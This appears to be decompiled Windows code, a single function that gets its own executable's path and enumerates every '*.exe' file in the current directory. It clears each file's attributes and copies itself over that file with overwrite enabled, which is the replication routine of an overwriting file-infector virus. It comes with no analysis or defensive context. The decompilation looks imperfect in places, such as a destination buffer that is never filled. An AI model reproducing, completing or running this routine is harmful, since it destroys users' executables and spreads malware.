int VM_1()
{
    unsigned int *v0;  // [bp-0x390]
    char v2;  // [bp-0x35c]
    char v3;  // [bp-0x330]
    char v4;  // [bp-0x10c]
    unsigned int *v6;  // eax
    unsigned int v8;  // eax

    GetModuleFileNameW(NULL, &v4, 0x100);
    v6 = FindFirstFileW(L"*.exe", &v2);
    v0 = v6;
    if (v6 == -1)
        return 1;
    SetFileAttributesW(&v3, 128);
    while (true)
    {
        CopyFileW(&v4, &v3, 0);
        v8 = FindNextFileW(v0, &v2);
        if (!v8)
            break;
        SetFileAttributesW(&v3, 128);
    }
    return v8;
}
